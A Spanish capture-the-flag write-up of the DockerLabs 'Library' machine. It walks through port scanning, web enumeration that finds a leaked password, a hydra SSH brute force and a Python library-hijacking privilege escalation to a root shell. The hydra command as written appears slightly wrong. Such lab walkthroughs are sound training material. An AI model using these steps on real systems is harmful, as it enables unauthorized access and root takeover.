# Library (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es de esas que te recuerdan que el sentido común es el menos común de los sentidos. Te plantas ante un servidor web que parece un sitio cualquiera, pero al final termina siendo una puerta abierta si sabes dónde mirar. No hay nada excesivamente raro, es el típico escenario donde la combinación de una mala gestión de credenciales y un despiste en un script de Python te regala el acceso total.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El ataque es directo y sin rodeos. Primero escaneamos para ver qué servicios están escuchando, buscamos información sensible en la web y usamos esa pista para entrar por SSH. Una vez dentro, solo queda aprovechar un script mal configurado con permisos de superusuario para saltar al usuario root.

---

## Paso 0: desplegar el laboratorio

```bash
unzip library.zip
sudo bash auto_deploy.sh library.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo devuelve lo básico: el puerto 22 para SSH y el 80 para HTTP. No hay más historia. Aquí lo que importa es el puerto 80, porque casi siempre es donde alguien ha dejado la puerta entornada por error.

---

## Paso 2: enumeración web y acceso inicial

Lo primero es ver qué hay en esa web. Paso un gobuster rápido para ver archivos ocultos y doy con un `index.php` (o algún archivo de respaldo) que suelta una cadena de texto bastante sospechosa. Parece una contraseña clara.

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt
```

Con la contraseña en mano, toca probar suerte por SSH. Como no sé el usuario, tiro de hydra y un diccionario de nombres de usuario estándar.

```bash
hydra -l users.txt -p 'contraseña_encontrada' ssh://172.17.0.2
```

Hydra canta rápido: el usuario es `carlos`. Entro por SSH y ya estoy dentro.

---

## Paso 3: escalada de privilegios

Ya dentro, lo primero que hago siempre es mirar qué puedo ejecutar como root. Un `sudo -l` rápido me enseña que carlos puede ejecutar un script en `/opt/script.py` como root.

```bash
sudo -l
```

Miro el contenido del script y veo que hace un `import shutil`. Ahí está el fallo. El script no llama a la librería de forma absoluta. Si creo un archivo llamado `shutil.py` en el mismo directorio donde está el script, Python va a importar mi archivo en lugar del original. Es un clásico de Python Library Hijacking que todavía funciona más veces de las que debería.

```bash
echo "import os; os.system('/bin/bash')" > /opt/shutil.py
```

Ahora solo ejecuto el script original con sudo y, como mi `shutil.py` se carga primero, se ejecuta el comando `bash` con privilegios totales.

```bash
sudo /usr/bin/python3 /opt/script.py
```

---

## Conclusión

La lección aquí es sencilla: no importa lo fuerte que sea tu cifrado si dejas las credenciales tiradas en un archivo de texto accesible o si programas scripts que cargan librerías de forma insegura. A mí lo que más me mosquea es que se sigan cometiendo errores tan básicos de rutas en scripts que corren como root.

Si vas a dejar que alguien ejecute algo con privilegios, asegúrate de que el entorno esté limpio y las rutas sean absolutas. De lo contrario, le estás poniendo la alfombra roja a cualquiera que entre en tu sistema.

---

Basado en el writeup de kaitemuak: https://github.com/kaiteMuak/DockerLabs/blob/main/Library/Library.md
